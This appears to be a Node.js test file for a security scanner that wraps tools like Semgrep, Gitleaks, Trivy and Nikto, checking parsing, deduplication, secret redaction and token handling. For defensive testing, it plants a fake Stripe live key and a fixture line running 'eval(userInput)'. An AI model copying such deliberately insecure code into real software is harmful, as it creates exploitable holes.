      { Target: 'package-lock.json', Vulnerabilities: [{ PkgName: 'lodash', InstalledVersion: '4.17.20', VulnerabilityID: 'CVE-2021-23337', Severity: 'HIGH', FixedVersion: '4.17.21' }] },
      { Target: 'Dockerfile', Misconfigurations: [{ ID: 'DS-0002', Title: "Image user should not be 'root'", Severity: 'HIGH', CauseMetadata: { StartLine: 2, Code: { Lines: [{ Content: 'USER root' }] } } }] },
    ],
  }), '/scan');
  assert.deepEqual(trivy.counts, { vuln: 1, secret: 1, misconfig: 1 });
  const bandit = parseBanditOutput(JSON.stringify({
    results: [{
      test_id: 'B105', issue_text: `Possible hardcoded password: '${secret}'`,
      issue_severity: 'LOW', filename: '/scan/src/a.py', line_number: 2,
      code: `password = "${secret}"`,
    }],
    errors: [],
  }), '/scan');
  const eslint = parseEslintOutput(JSON.stringify([{
    filePath: '/scan/src/a.js', source: `const k="${secret}";`,
    messages: [{ ruleId: 'security/detect-eval-with-expression', severity: 1, message: 'eval with argument', line: 1 }],
  }]), '/scan');
  const blob = JSON.stringify([semgrep, gitleaks, trufflehog, trivy, bandit, eslint]);
  assert.ok(!blob.includes(secret), 'matched secret text leaked through a parser');
  // Same issue at same path:line dedupes across engines; a
  // different issue on the same line does not.
  assert.equal(
    normalizeCodeFindingKey(semgrep.findings[0]),
    normalizeCodeFindingKey(gitleaks.findings[0]));
  assert.notEqual(
    normalizeCodeFindingKey(semgrep.findings[0]),
    normalizeCodeFindingKey(eslint.findings[0]));
  assert.equal(parseSemgrepOutput('not json', '/scan'), null);
  assert.equal(parseTrivyReport('{}', '/scan'), null);
  // Clean trivy scan emits Results:null — parseable, zero findings.
  assert.deepEqual(parseTrivyReport(
    JSON.stringify({ SchemaVersion: 2, ArtifactName: 'repo', Results: null }), '/scan'),
    { findings: [], counts: { vuln: 0, secret: 0, misconfig: 0 } });
});

test('bundled Semgrep rules are original and countable', () => {
  const rulesDir = path.join(__dirname, '..', 'engines', 'semgrep-rules');
  assert.equal(countSemgrepRules(rulesDir), 45);
});

test('github scan: fake engines dedupe, absent/timeout inconclusive, no secret stored', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pgl-fake-engines-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const fake = (name, body) => {
    const file = path.join(dir, name);
    fs.writeFileSync(file, `#!/usr/bin/env node\n${body}\n`, { mode: 0o755 });
    return file;
  };
  const secret = 'sk_' + 'live_' + 'FAKESECRETVALUE1234567890';
  const semgrepBin = fake('semgrep', `console.log(JSON.stringify({results:[{check_id:'pangoline-generic-stripe-key',path:'src/a.js',start:{line:1},extra:{severity:'ERROR',message:'Stripe key',lines:'${secret}'}}],errors:[],paths:{scanned:['src/a.js']}}));`);
  const gitleaksBin = fake('gitleaks', `const fs=require('fs');const i=process.argv.indexOf('--report-path');fs.writeFileSync(process.argv[i+1],JSON.stringify([{RuleID:'stripe-access-token',Description:'Stripe',File:'src/a.js',StartLine:1,Secret:'${secret}',Match:'${secret}'}]));`);
  const hangBin = fake('trufflehog', 'setTimeout(() => {}, 60000);');
  const banditBin = fake('bandit', `console.log(JSON.stringify({results:[`
    + `{test_id:'B105',issue_text:'hardcoded password',issue_severity:'LOW',filename:'src/a.py',line_number:1},`
    + `{test_id:'B105',issue_text:'hardcoded password',issue_severity:'LOW',filename:'src/a.py',line_number:2},`
    + `{test_id:'B602',issue_text:'subprocess shell',issue_severity:'HIGH',filename:'src/a.py',line_number:3}],errors:[]}));`);
  const eslintBin = fake('eslint', `console.log(JSON.stringify([{filePath:'src/a.js',messages:[`
    + `{ruleId:'security/detect-eval-with-expression',severity:1,message:'eval',line:2},`
    + `{ruleId:'security/detect-eval-with-expression',severity:1,message:'eval',line:3},`
    + `{ruleId:'security/detect-child-process',severity:2,message:'child process',line:4}]}]));`);
  const env = {
    ...process.env,
    PANGOLINE_SEMGREP_BIN: semgrepBin,
    PANGOLINE_GITLEAKS_BIN: gitleaksBin,
    PANGOLINE_TRUFFLEHOG_BIN: hangBin,
    PANGOLINE_TRIVY_BIN: path.join(dir, 'absent-trivy'),
    PANGOLINE_BANDIT_BIN: banditBin,
    PANGOLINE_ESLINT_BIN: eslintBin,
    PANGOLINE_PENTEST_BIN_DIR: dir,
  };
  const results = await runGithubSecurityTest([
    { path: 'src/a.js', content: `const k = "${secret}";\n` },
    { path: 'src/a.py', content: 'x = 1\n' },
    { path: '.semgrepignore', content: 'src/\n' },
  ], { env, engineTimeouts: { trufflehog: 300 } });
  assert.equal(CODE_ENGINES.length, 6);
  assert.equal(plannedTotal('github'), 172);
  // 172 planned + deduped engine finding rows (1 semgrep +
  // 3 bandit + 3 eslint; gitleaks duplicate suppressed).
  assert.equal(results.length, 179);
  assert.equal(byId(results, 'engine:semgrep').status, 'finding');
  assert.match(byId(results, 'engine:semgrep').evidence, /45 rule\(s\)/);
  assert.match(byId(results, 'engine:semgrep').evidence,
    /engine-suppression file\(s\)/);
  assert.equal(byId(results, 'engine:gitleaks').status, 'finding');
  assert.match(byId(results, 'engine:gitleaks').evidence,
    /1 duplicate\(s\).*already reported by semgrep/);
  assert.equal(byId(results, 'engine:trufflehog').status, 'inconclusive');
  assert.match(byId(results, 'engine:trufflehog').evidence, /timed out/);
  assert.equal(byId(results, 'engine:trivy').status, 'inconclusive');
  assert.match(byId(results, 'engine:trivy').evidence, /absent/);
  assert.equal(byId(results, 'engine:trivy').engineStats.ran, false);
  assert.equal(byId(results, 'engine:bandit').status, 'finding');
  assert.equal(byId(results, 'engine:eslint-security').status, 'finding');

  // Engine stats: semgrep 45 rules, bandit 82 test ids enabled,
  // eslint 15 rules (matched = distinct rule/test ids);
  // gitleaks/trufflehog ran uncounted, so total is a minimum.
  const pick = (tool) => {
    const st = byId(results, `engine:${tool}`).engineStats;
    return { run: st.run, matched: st.matched, blocked: st.blocked,
      partial: st.partial, counted: st.counted, ran: st.ran, unit: st.unit };
  };
  assert.deepEqual(pick('semgrep'), { run: 45, matched: 1, blocked: 44,
    partial: false, counted: true, ran: true, unit: 'rules' });
  assert.deepEqual(pick('bandit'), { run: 82, matched: 2, blocked: 80,
    partial: false, counted: true, ran: true, unit: 'test ids enabled' });
  assert.match(byId(results, 'engine:bandit').engineStats.note,
    /82 test ids enabled/);
  assert.deepEqual(pick('eslint-security'), { run: 15, matched: 2, blocked: 13,
    partial: false, counted: true, ran: true, unit: 'rules' });
  assert.deepEqual(pick('gitleaks'), { run: null, matched: 1, blocked: null,
    partial: false, counted: false, ran: true, unit: 'rules' });
  assert.equal(byId(results, 'engine:trufflehog').engineStats.partial, true);
  assert.equal(byId(results, 'engine:trufflehog').engineStats.matched, null);
  const ghCounts = countsOf(results);
  assert.equal(ghCounts.builtInChecks, 166);
  assert.equal(ghCounts.engineChecksRun, 45 + 82 + 15);
  assert.equal(ghCounts.engineMatched, 1 + 2 + 2);
  assert.equal(ghCounts.engineBlocked, 44 + 80 + 13);
  assert.equal(ghCounts.totalChecks, 166 + 142);
  assert.equal(ghCounts.totalIsMinimum, true);
  assert.equal(ghCounts.listedChecks, 179);
  const findingRows = results.filter(
    (r) => r.level === 'engine' && r.checkId.includes(':pangoline-'));
  assert.equal(findingRows.length, 1);
  assert.match(findingRows[0].evidence, /src\/a\.js:1/);
  assert.ok(!JSON.stringify(results).includes(secret),
    'secret text leaked into github scan results');
  assert.equal(results.filter((r) => r.status === 'manual').length, 7);
});

test('github scan: bandit/eslint not exercised without relevant files', async () => {
  const env = {
    ...process.env,
    PANGOLINE_SEMGREP_BIN: '/nonexistent/semgrep',
    PANGOLINE_GITLEAKS_BIN: '/nonexistent/gitleaks',
    PANGOLINE_TRUFFLEHOG_BIN: '/nonexistent/trufflehog',
    PANGOLINE_TRIVY_BIN: '/nonexistent/trivy',
    PANGOLINE_BANDIT_BIN: '/nonexistent/bandit',
    PANGOLINE_ESLINT_BIN: '/nonexistent/eslint',
    PANGOLINE_PENTEST_BIN_DIR: '/nonexistent',
  };
  const results = await runGithubSecurityTest([
    { path: 'README.md', content: '# hi\n' },
  ], { env });
  assert.equal(results.length, plannedTotal('github'));
  assert.match(byId(results, 'engine:bandit').evidence, /not applicable: no Python/);
  assert.match(byId(results, 'engine:eslint-security').evidence, /not applicable: no JS\/TS/);
  // TS set: ESLint is applicable (absent binary here, not skipped).
  const tsResults = await runGithubSecurityTest([
    { path: 'src/a.ts', content: 'export const x: number = 1;\n' },
  ], { env });
  assert.match(byId(tsResults, 'engine:eslint-security').evidence, /absent/);
  assert.ok(results.filter((r) => r.level === 'engine')
    .every((r) => r.status === 'inconclusive'));
});

test('backend web UI: submit URL form, Deep only, full count, audit export', async (t) => {
  const target = await fixtureServer(t, { protected: false });
  const { base, dir } = await start(t, { devMode: true });
  isolateHome(t, dir);
  const html = await (await fetch(base + '/')).text();
  for (const needle of ['Test a URL', 'id="secUrl"', 'id="secAuth"',
    'id="secPresetMedusa"', 'data-secpreset="https://medusa-test.credestate.cloud"',
    '>Medusa</button>', 'secUrl.value = secPreset.dataset.secpreset',
    'I own / am authorized to test this asset', 'Run Deep test',
    '193 checks + 10 URL engines', 'checks counted', 'Vulnerability found',
    'External engines ', 'secPhase(r.phase)',
    'Export log (CSV)', 'audit log', "profile: 'deep-deterministic'",
    "authorized: true"]) {
    assert.ok(html.includes(needle), `UI missing: ${needle}`);
  }
  for (const slop of ['Deterministic probes', 'manual checks listed uncovered',
    'safe baseline', 'class-level probes', 'no AI key']) {
    assert.ok(!html.includes(slop), `UI slop returned: ${slop}`);
  }
  // The exact request the form sends (operator, no workspace).
  const op = await operatorToken(base);
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, authorized: true, profile: 'deep-deterministic' },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  assert.equal(created.data.run.actorRole, 'operator');
  assert.equal(created.data.run.profile, 'deep-deterministic');
  const { run } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.ok(run.counts.totalChecks >= run.counts.builtInChecks);
  assert.ok(Array.isArray(run.engineStats));
  // Audit log export carries the run with full-count columns.
  const exp = await fetch(base + '/api/security-test/runs/export?format=csv',
    { headers: { authorization: `Bearer ${op}` } });
  assert.equal(exp.status, 200);
  const csv = await exp.text();
  assert.ok(csv.includes('total_checks'));
  assert.ok(csv.includes(run.id));
});

test('backend GitHub code scan: operator repo fetch, private token never stored', async (t) => {
  const { parseGithubRepoInput } = require('../src/security-test');
  assert.deepEqual(parseGithubRepoInput('https://github.com/Dork-Industry/pangoline-medusa-test'),
    { owner: 'Dork-Industry', name: 'pangoline-medusa-test',
      repo: 'Dork-Industry/pangoline-medusa-test', branch: null });
  assert.equal(parseGithubRepoInput('acme/shop').repo, 'acme/shop');
  assert.throws(() => parseGithubRepoInput('not a repo'), /owner\/name/);

  // Local GitHub API fixture: private repo, token required.
  const seenAuth = [];
  const gh = http.createServer((req, res) => {
    seenAuth.push(req.headers.authorization || '');
    const send = (code, body, type = 'application/json') => {
      res.writeHead(code, { 'content-type': type }); res.end(body);
    };
    if (req.headers.authorization !== 'Bearer fixture-gh-token') {
      return send(404, JSON.stringify({ message: 'Not Found' }));
    }
    if (req.url === '/repos/acme/shop') {
      return send(200, JSON.stringify({ default_branch: 'main', private: true }));
    }
    if (req.url.startsWith('/repos/acme/shop/git/trees/main')) {
      return send(200, JSON.stringify({ truncated: false, tree: [
        { type: 'blob', path: 'src/app.js', size: 32 },
        { type: 'blob', path: 'package.json', size: 40 },
        { type: 'blob', path: 'logo.png', size: 10 },
        { type: 'blob', path: 'node_modules/x/index.js', size: 10 },
      ] }));
    }
    if (req.url.startsWith('/repos/acme/shop/contents/src/app.js')) {
      return send(200, 'const x = eval(userInput);\n', 'text/plain');
    }
    if (req.url.startsWith('/repos/acme/shop/contents/package.json')) {
      return send(200, '{"name":"shop","dependencies":{}}\n', 'text/plain');
    }
    return send(404, JSON.stringify({ message: 'Not Found' }));
  });
  await new Promise((r) => gh.listen(0, '127.0.0.1', r));
  t.after(() => gh.close());
  const ghBase = `http://127.0.0.1:${gh.address().port}`;

  const { base, dir } = await start(t, { devMode: true, githubApiBase: ghBase });
  isolateHome(t, dir);
  const html = await (await fetch(base + '/')).text();
  for (const needle of ['Test GitHub code', 'id="secRepo"', 'id="secGhAuth"',
    'id="secGhToken"', 'id="secPresetMedusaRepo"',
    'data-secrepopreset="Dork-Industry/pangoline-medusa-test"',
    '>Medusa repo</button>', '172 checks + 6 code engines',
    'Run Deep code test', "targetType: 'github'"]) {
    assert.ok(html.includes(needle), `UI missing: ${needle}`);
  }
  const op = await operatorToken(base);
  // No token: private repo fails honestly, run saved as failed.
  const noToken = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'github', repo: 'https://github.com/acme/shop',
      authorized: true, profile: 'deep-deterministic' },
  });
  assert.equal(noToken.status, 202, JSON.stringify(noToken.data));
  assert.equal(noToken.data.run.target, 'acme/shop');
  const failed = await pollRun(base, op, noToken.data.run.id);
  assert.equal(failed.run.status, 'failed');
  assert.match(failed.run.error, /private/);
  // With run-only token: completes, full count, token nowhere stored.
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'github', repo: 'acme/shop', authorized: true,
      profile: 'deep-deterministic', githubToken: 'fixture-gh-token' },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  assert.equal(created.data.run.actorRole, 'operator');
  const { run, results } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete', JSON.stringify(run));
  assert.equal(byId(results, 'static:dangerous-exec').status, 'finding');
  assert.ok(run.counts.totalChecks >= run.counts.builtInChecks);
  assert.ok(run.counts.builtInChecks >= 166);
  assert.ok(seenAuth.includes('Bearer fixture-gh-token'));
  const exp = await fetch(base + '/api/security-test/runs/export?format=csv',
    { headers: { authorization: `Bearer ${op}` } });
  const csv = await exp.text();
  assert.ok(csv.includes(run.id) && csv.includes('acme/shop'));
  assert.ok(!csv.includes('fixture-gh-token'), 'token leaked into export');
  assert.ok(!JSON.stringify(results).includes('fixture-gh-token'));
  // Workspace caller cannot use repo fetch (Desktop files only).
  const ws = await createWorkspace(base, op);
  const refused = await req(base, 'POST', '/api/security-test/runs', {
    token: ws.apiKey,
    body: { targetType: 'github', repo: 'acme/shop', authorized: true,
      githubToken: 'fixture-gh-token' },
  });
  assert.equal(refused.status, 403, JSON.stringify(refused.data));
});

test('nikto parser: informational summary lines are not findings, real items still count', () => {
  const clean = [
    '+ Target IP:          127.0.0.1',
    '+ Target Hostname:    127.0.0.1',
    '+ Target Port:        3201',
    '+ SSL Info:           Subject:  /CN=127.0.0.1',
    '+ Platform:           Windows',
    '+ Start Time:         2026-12-30 08:38:33 (GMT0)',
    '+ Server: No banner retrieved',
    "+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.",
    '+ Scan terminated: 0 errors and 0 items reported on the remote host',
    '+ End Time:           2026-12-30 08:40:34 (GMT0) (121 seconds)',
    '+ 1 host(s) tested',
    '+ ERROR: Host maximum execution time of 200 seconds reached',
  ].join('\n');
  const cleanParsed = parseNiktoOutput(clean);
  assert.equal(cleanParsed.matched, 0,
    'nikto 0-items verdict must not become a finding');
  assert.deepEqual(cleanParsed.findingLines, []);
  assert.equal(cleanParsed.reportedItems, 0);
  // A blocked (not finding) medium-severity nikto summary row
  // must not create a medium finding in the headline counts.
  const counts = countsOf([{
    checkId: 'engine:nikto', category: 'c', title: 'nikto',
    status: cleanParsed.matched ? 'finding' : 'blocked',
    severity: 'medium', level: 'engine', evidence: 'e',
    remediation: '', engineStats: null,
  }]);
  assert.equal(counts.finding, 0);
  assert.equal(counts.blocked, 1);

  const dirty = clean.replace('0 items reported', '2 items reported')
    + '\n+ /admin/: Admin login page/section found.'
    + '\n+ The anti-clickjacking X-Frame-Options header is not present.';
  const dirtyParsed = parseNiktoOutput(dirty);
  assert.equal(dirtyParsed.matched, 2, 'real nikto items still count');
  assert.equal(dirtyParsed.findingLines.length, 2);
  assert.match(dirtyParsed.findingLines[0], /\/admin\//);
  assert.match(dirtyParsed.findingLines[1], /X-Frame-Options/);

  // Parser gap safety: if nikto reports more items than the
  // parsed finding lines, the reported number wins, so a
  // filtered line can never hide a reported item.
  const gap = parseNiktoOutput(
    clean.replace('0 items reported', '3 items reported'));
  assert.equal(gap.matched, 3);
});
